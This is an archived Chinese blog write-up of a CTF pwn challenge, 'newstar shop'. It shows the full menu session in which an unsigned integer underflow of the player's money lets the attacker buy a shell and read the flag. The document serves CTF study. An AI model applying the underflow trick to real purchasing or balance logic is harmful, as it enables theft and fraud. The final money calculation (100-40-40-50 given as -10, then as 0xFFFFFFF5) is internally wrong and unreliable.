---
title: newstar2023 week1 - newstar shop
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/26/W1_newstar_shop
published_at: '2023-09-26'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:7af1b7fc7fbeaf35f05350291cf5a9f80071884b86a9c1328eb21e4addb53138
---

> **原文标题**：newstar2023 week1 - newstar shop
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/26/W1_newstar_shop>
> **发布日期**：2023-09-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`newstar_shop`, 保护全开
ghidra分析为64位程序

## 解题思路

根据逆向结果，持有的钱会先转换成uint，那么只要使持有的钱下溢，
就可以购买天价终端了

注意：don't choose只能用一次

## EXPLOIT

nc node4.buuoj.cn 28760

以下为输入输出，输入会用**表示

```iseeu
=================
1.Go to the shop
2.Make some money
3.Don't choose
=================

**1**
=============================
===Welcome to newstar shop===
=============================
1.newstar's gift          20$
2.pwn write up            40$
3.shell                 9999$

All things are only available for one day!
What do you want to buy?

**2**
You buy a pwn write up
That is free after the match,haha

=================
1.Go to the shop
2.Make some money
3.Don't choose
=================

**1**
=============================
===Welcome to newstar shop===
=============================
1.newstar's gift          20$
2.pwn write up            40$
3.shell                 9999$

All things are only available for one day!
What do you want to buy?

**2**
You buy a pwn write up
That is free after the match,haha

=================
1.Go to the shop
2.Make some money
3.Don't choose
=================

**3**
You shouldn't choose this
Please remember, the shop owner doesn't like his secret to be found
To punish your choice, you will lose 50$ and you will never be able to choose it!

=================
1.Go to the shop
2.Make some money
3.Don't choose
=================

**1**
=============================
===Welcome to newstar shop===
=============================
1.newstar's gift          20$
2.pwn write up            40$
3.shell                 9999$

All things are only available for one day!
What do you want to buy?

**3**
How do you buy it?

**cat flag**
flag{你猜}
```

money变化：100 - 40 - 40 - 50 -> -10 -> 0xFFFFFFF5

Done.
